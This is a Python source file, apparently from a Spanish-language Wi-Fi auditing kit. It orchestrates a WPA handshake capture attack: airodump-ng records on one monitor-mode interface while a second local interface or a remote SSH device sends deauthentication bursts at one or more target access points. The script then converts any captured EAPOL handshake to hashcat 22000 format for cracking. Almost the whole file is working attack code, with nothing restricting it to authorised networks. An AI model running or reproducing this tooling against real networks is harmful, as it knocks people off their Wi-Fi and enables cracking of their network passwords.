#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""kit · wifi-multi (v1.44.0): captura WPA en una interfaz mientras OTRO
plano lanza las desautenticaciones — una segunda interfaz local en modo
monitor o un dispositivo remoto con el auditor instalado (SSH, p. ej. las
Orange Pi del banco). La captura no cambia de modo ni pierde balizas; el
inyector puede colocarse junto al AP. Sin secretos en pantalla: la contraseña
SSH viaja solo por la variable SSHPASS."""
import argparse
import copy
import os
import re
import shutil
import signal
import subprocess
import sys
import time
from pathlib import Path

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from i18n import t  # noqa: E402

BSSID_RE = re.compile(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$")

_interrumpido = False


def _limitar_captura():
    # como en extras_wifi: la captura vive en su propio grupo para poder
    # matarla entera (airoddump fork-ea hijos)
    os.setpgrp()


def _home_usuario():
    """Home del usuario que invoca: bajo sudo Path.home() sería /root y las
    capturas acabarían en /root/capturas_wifi, fuera de la vista del usuario."""
    if os.geteuid() == 0 and os.environ.get("SUDO_USER"):
        try:
            import pwd
            return Path(pwd.getpwnam(os.environ["SUDO_USER"]).pw_dir)
        except KeyError:
            pass
    return Path.home()

def _modo_monitor(interfaz):
    iw = shutil.which("iw") or shutil.which("iw", path="/usr/sbin")
    if not iw:
        return None
    try:
        salida = subprocess.run([iw, "dev", interfaz, "info"],
                                capture_output=True, text=True, timeout=10,
                                check=False).stdout
    except (OSError, subprocess.SubprocessError):
        return None
    return "monitor" if "type monitor" in salida else None


def _clientes_del_csv(ruta, bssid=None):
    """MACs de estaciones asociadas al AP (sección Station del CSV).

    Con `bssid`, solo las asociadas A ESE BSSID: airodump lista también
    estaciones «(not associated)» que simplemente sondeaban el canal, y
    esas no son objetivo válido de un deauth dirigido.
    """
    clientes = set()
    try:
        lineas = Path(ruta).read_text(encoding="utf-8",
                                      errors="replace").splitlines()
    except OSError:
        return clientes
    en_station = False
    for linea in lineas:
        if linea.startswith("Station"):
            en_station = True
            continue
        if en_station and "," in linea:
            campos = [c.strip() for c in linea.split(",")]
            if BSSID_RE.match(campos[0] or ""):
                if bssid and len(campos) > 5 and \
                        campos[5].upper() != bssid.upper():
                    continue
                clientes.add(campos[0].upper())
    return clientes


def _captura_real(base):
    """El fichero de captura que airodump-ng escribe de verdad: esta versión
    lo llama -NN.cap y numera saltándose el marcador que tocamos en t=0."""
    mejor = None
    for ext in ("cap", "pcap"):
        for p in base.parent.glob(base.name + "-*." + ext):
            try:
                size = p.stat().st_size
            except OSError:
                continue
            if size >= 100 and (mejor is None or size > mejor[0]):
                mejor = (size, p)
    return mejor[1] if mejor else None


def _handshake(base, conversor, destino):
    """True si la captura acumulada ya contiene EAPOL convertible."""
    pcap = _captura_real(base)
    if pcap is None:
        return False
    try:
        subprocess.run([conversor, "-o", str(destino), str(pcap)],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                       timeout=60, check=False)
    except (OSError, subprocess.SubprocessError):
        return False
    try:
        # formato hc22000 real: "WPA*02*…" es handshake EAPOL; "WPA*01*…"
        # es solo PMKID y NO cuenta como handshake capturado
        return "WPA*02*" in destino.read_text(encoding="utf-8",
                                           errors="replace")
    except OSError:
        return False


def _orden_inyector(args, script_dir):
    """(orden, env_extra, describe) del plano que lanza los deauth."""
    base = ["--bssid", args.bssid, "--golpes", str(args.rafaga),
            "--canal", str(args.canal)]
    if args.cliente:
        base += ["--cliente", args.cliente]
    if args.inyector:
        orden = [sys.executable, str(script_dir / "extras_wifi.py"),
                 "wifi-deauth", "--interfaz", args.inyector] + base
        return orden, None, t("multi.injector.local",
                              "interfaz local {iface}", iface=args.inyector)
    ruta = args.remoto_ruta
    remoto = [f"bash {ruta} --tipo wifi-deauth "
              f"--interfaz {args.remoto_interfaz} --golpes {args.rafaga} "
              f"--bssid {args.bssid} --yes"]
    if args.cliente:
        remoto[0] += f" --cliente {args.cliente}"
    ssh = ["ssh", "-o", "BatchMode=yes", "-o", "ConnectTimeout=8",
           args.remoto, remoto[0]]
    if os.environ.get("SSHPASS"):
        sshpass = shutil.which("sshpass")
        if not sshpass:
            raise ValueError(t("multi.sshpass_missing",
                               "la contraseña SSH pide sshpass "
                               "(paquete sshpass) o usa clave pública"))
        # BatchMode SÍ: sin contraseña; con sshpass NO, porque BatchMode
        # deshabilita el prompt de password que sshpass responde y ssh
        # sale siempre con rc 255
        ssh = [sshpass, "-e", "ssh", "-o", "ConnectTimeout=8",
               args.remoto, remoto[0]]
    return ssh, None, t("multi.injector.remote", "dispositivo remoto {host}",
                        host=args.remoto)


def wifi_multi(args, seco=False):
    # --bssid y --canal admiten listas separadas por comas (espacios
    # ignorados): el multi-ataque recorre los objetivos de uno en uno con el
    # mismo presupuesto (--golpes y --segundos son POR objetivo)
    bssids = [b.strip().upper() for b in (args.bssid or "").split(",")
              if b.strip()]
    canales = [c.strip() for c in str(args.canal or "").split(",")
               if c.strip()]
    if not bssids:
        raise ValueError(t("multi.invalid_bssid", "BSSID inválido"))
    if len(canales) == 1 and len(bssids) > 1:
        canales = canales * len(bssids)
    if len(canales) != len(bssids):
        raise ValueError(t("multi.channel_count",
                           "da un canal por BSSID (listas separadas por "
                           "comas del mismo tamaño)"))
    for b in bssids:
        if not BSSID_RE.match(b):
            raise ValueError(t("multi.invalid_bssid", "BSSID inválido")
                             + f": {b}")
    rcs = []
    for idx, (b, c) in enumerate(zip(bssids, canales), 1):
        if len(bssids) > 1:
            print(t("multi.target_progress", "objetivo {i}/{n}: {b} "
                    "(canal {c})", i=idx, n=len(bssids), b=b, c=c))
        sub = copy.copy(args)
        sub.bssid, sub.canal = b, int(c)
        rcs.append(_multi_uno(sub, seco))
        if _interrumpido:
            break
    if len(bssids) > 1:
        print(t("multi.summary", "resumen por objetivo: {det}",
                det=", ".join(f"{b}={r}" for b, r in zip(bssids, rcs))))
    if 0 in rcs:
        return 0
    return rcs[-1] if rcs else 3


def _multi_uno(args, seco=False):
    script_dir = Path(__file__).resolve().parent
    if not BSSID_RE.match(args.bssid or ""):
        raise ValueError(t("multi.invalid_bssid", "BSSID inválido"))
    if not 1 <= args.canal <= 233:
        raise ValueError(t("multi.invalid_channel", "canal fuera de 1..233"))
    if bool(args.inyector) == bool(args.remoto):
        raise ValueError(t("multi.injector_required",
                           "elige UN plano inyector: --inyector (segunda "
                           "interfaz local) o --remoto usuario@equipo"))
    if not 1 <= args.rafaga <= 50 or not 0 <= args.golpes <= 200:
        raise ValueError(t("multi.invalid_bursts",
                           "--rafaga 1..50 y --golpes 0..200 (0 = repetir "
                           "cada intervalo hasta el final de la captura)"))
    if not 10 <= args.segundos <= 1800:
        raise ValueError(t("multi.invalid_duration",
                           "--segundos entre 10 y 1800"))
    if args.golpes and args.rafaga > args.golpes:
        args.rafaga = args.golpes
    if args.interfaz == args.inyector:
        raise ValueError(t("multi.same_interface",
                           "captura e inyector deben ser interfaces "
                           "distintas (para eso es el multi-ataque)"))
    if seco:
        orden, _, describe = _orden_inyector(args, script_dir)
        print("Plan: " + t(
            "multi.plan",
            "capturar {secs}s en {iface} (monitor, canal {canal}) de {bssid} "
            "mientras {inyector} envía tandas de {rafaga} deauth "
            "(total {golpes}) cada {intervalo}s; convertir a 22000 al ver "
            "el handshake",
            secs=args.segundos, iface=args.interfaz, canal=args.canal,
            bssid=args.bssid, inyector=describe, rafaga=args.rafaga,
            golpes=(args.golpes or t("multi.until_end_label",
                                     "hasta el final de la captura")),
            intervalo=args.intervalo))
        print("  " + " ".join(orden))
        return 0
    airodump = shutil.which("airodump-ng")
    conversor = shutil.which("hcxpcapngtool")
    if not airodump:
        raise ValueError(t("multi.missing_airodump",
                           "falta airodump-ng (paquete aircrack-ng)"))
    if not conversor:
        raise ValueError(t("multi.missing_hcx",
                           "falta hcxpcapngtool (paquete hcxtools); sin él "
                           "no se certifica el handshake"))
    if _modo_monitor(args.interfaz) != "monitor":
        raise ValueError(t("multi.capture_not_monitor",
                           "{iface} no está en modo monitor (activa primero "
                           "la interfaz de CAPTURA; el inyector va aparte)",
                           iface=args.interfaz))
    if args.inyector and _modo_monitor(args.inyector) != "monitor":
        raise ValueError(t("multi.injector_not_monitor",
                           "{iface} (inyector) no está en modo monitor",
                           iface=args.inyector))
    os.umask(0o077)
    carpeta = _home_usuario() / "capturas_wifi"
    carpeta.mkdir(exist_ok=True)
    base = carpeta / f"wifi-multi_{time.strftime('%Y%m%d-%H%M%S')}"
    (base.parent / (base.name + "-01.cap")).touch()  # t=0: existe = arrancó
    csv = None  # se resuelve al primer glob (airoddump numera -NN.csv)
    destino = base.parent / (base.name + ".22000")
    print("ARTEFACTO=" + str(destino))
    orden, _, describe = _orden_inyector(args, script_dir)
    print(t("multi.start",
            "capturando en {iface} (canal {canal}) mientras {inyector} "
            "lanza las desautenticaciones; Ctrl-C termina y conserva lo "
            "capturado", iface=args.interfaz, canal=args.canal,
            inyector=describe))
    global _interrumpido

    def _interrupcion(_sig, _frame):
        global _interrumpido
        _interrumpido = True

    anterior_int = signal.signal(signal.SIGINT, _interrupcion)
    anterior_term = signal.signal(signal.SIGTERM, _interrupcion)
    cazador = subprocess.Popen(
        [airodump, "--bssid", args.bssid, "-c", str(args.canal),
         "-w", str(base), "--output-format", "pcap,csv", args.interfaz],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        preexec_fn=_limitar_captura)
    inicio = time.monotonic()
    fin = time.monotonic() + args.segundos
    enviados = 0
    exito = False
    try:
        time.sleep(5)  # ventana mínima para ver asociados en el CSV
        csvs = sorted(base.parent.glob(base.name + "-*.csv"),
                      key=lambda p: p.stat().st_size if p.exists() else 0)
        clientes = _clientes_del_csv(str(csvs[-1]), args.bssid) if csvs else set()
        if not clientes:
            print(t("multi.no_clients_warning",
                    "AVISO: 0 clientes asociados visibles en el canal; el "
                    "deauth no producirá handshake si nadie estaba "
                    "conectado (conecta un dispositivo y repite)"))
        while time.monotonic() < fin and not _interrumpido:
            restantes = args.golpes - enviados
            if args.golpes and restantes <= 0:
                # --segundos es la DURACIÓN por objetivo, no sólo un techo:
                # con los deauths agotados la captura sigue hasta el tope
                # (los clientes pueden reconectar y negociar más tarde)
                print(t("multi.capture_only_until_cap",
                        "deauths agotados; la captura sigue sola hasta el "
                        "tope de {s}s", s=args.segundos))
                while time.monotonic() < fin and not _interrumpido:
                    time.sleep(1)
                    if _handshake(base, conversor, destino):
                        exito = True
                        break
                break
            tanda = min(args.rafaga, restantes) if args.golpes \
                else args.rafaga
            orden_t = list(orden)
            for i, v in enumerate(orden_t):  # rafaga efectiva por tanda
                if v == "--golpes":
                    orden_t[i + 1] = str(tanda)
            try:
                res = subprocess.run(orden_t, stdout=subprocess.DEVNULL,
                                     stderr=subprocess.DEVNULL,
                                     timeout=6 * tanda + 60, check=False)
                if res.returncode != 0:
                    # un rc!=0 NO corta la captura: con un inyector diferido
                    # (retrasar) el SSH cae justo porque la tanda YA va
                    # desasada; lo que importa es seguir sondeando el pcap
                    print(t("multi.injector_error",
                            "el inyector respondió rc={rc}; si usa monitor "
                            "diferido la tanda sigue su ciclo — seguimos "
                            "capturando", rc=res.returncode))
            except (OSError, subprocess.SubprocessError):
                print(t("multi.injector_failed",
                        "fallo enviando la tanda; sigue la captura, "
                        "revisa el plano inyector"))
            enviados += tanda
            if args.golpes:
                print(t("multi.burst_sent", "tanda {n}/{total} enviada "
                        "(inyector: {inyector})",
                        n=enviados, total=args.golpes, inyector=describe))
            else:
                print(t("multi.burst_sent_open",
                        "tanda {n} enviada ({r} deauth; se repiten hasta "
                        "el final de la captura; inyector: {inyector})",
                        n=enviados, r=tanda, inyector=describe))
            hasta = min(time.monotonic() + args.intervalo, fin)
            while time.monotonic() < hasta and not _interrumpido:
                time.sleep(1)
                if _handshake(base, conversor, destino):
                    exito = True
                    break
            if exito or _interrumpido:
                break
        if not exito:
            exito = _handshake(base, conversor, destino)
    finally:
        signal.signal(signal.SIGINT, anterior_int)
        signal.signal(signal.SIGTERM, anterior_term)
        try:
            os.killpg(cazador.pid, signal.SIGTERM)
            for _ in range(10):
                if cazador.poll() is not None:
                    break
                time.sleep(0.5)
            if cazador.poll() is None:
                os.killpg(cazador.pid, signal.SIGKILL)
        except (ProcessLookupError, PermissionError):
            pass
        _handshake(base, conversor, destino)  # vuelco final (fsync de airodump)
    if os.geteuid() == 0 and os.environ.get("SUDO_UID"):
        # los artefactos viven en el home del invocador: que pueda leerlos
        uid = int(os.environ["SUDO_UID"])
        gid = int(os.environ.get("SUDO_GID") or uid)
        for f in base.parent.glob(base.name + "*"):
            try:
                os.chown(f, uid, gid)
            except OSError:
                pass
    real = _captura_real(base) or Path(str(base) + "-01.cap")
    if exito:
        print(t("multi.handshake_captured",
                "handshake capturado: {artefacto} (captura en {pcap}); "
                "crack con --tipo wifi",
                artefacto=destino, pcap=real))
        return 0
    if _interrumpido:
        print(t("multi.interrupted",
                "interrumpido; captura parcial en {pcap}", pcap=real))
        return 130
    print(t("multi.no_handshake",
            "sin handshake tras {n} deauth en {s}s: inconcluyente "
            "(¿clientes asociados? ¿inyector en el canal del AP?)",
            n=enviados, s=int(time.monotonic() - inicio)))
    return 3


def main(argv=None):
    p = argparse.ArgumentParser(prog="extras_multi.py")
    sub = p.add_subparsers(dest="modo", required=True)
    m = sub.add_parser("wifi-multi")
    m.add_argument("--interfaz", required=True,
                   help="interfaz de CAPTURA (monitor)")
    m.add_argument("--bssid", required=True)
    m.add_argument("--canal", required=True)
    m.add_argument("--cliente")
    m.add_argument("--inyector", help="segunda interfaz local (monitor)")
    m.add_argument("--remoto", help="usuario@equipo con el auditor (SSH)")
    m.add_argument("--remoto-ruta",
                   default="/root/auditoria_generica/auditor_generico.sh")
    m.add_argument("--remoto-interfaz", default="wlan0")
    m.add_argument("--golpes", type=int, default=8,
                   help="deauth totales (repartidos en tandas)")
    m.add_argument("--rafaga", type=int, default=4,
                   help="deauth por tanda (1-50)")
    m.add_argument("--intervalo", type=int, default=10,
                   help="segundos entre tandas y sondeo de handshake")
    m.add_argument("--segundos", type=int, default=120,
                   help="presupuesto total de captura (10-1800)")
    m.add_argument("--dry-run", action="store_true")
    args = p.parse_args(argv)
    try:
        return wifi_multi(args, seco=args.dry_run)
    except ValueError as error:
        print(f"ERROR: {error}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
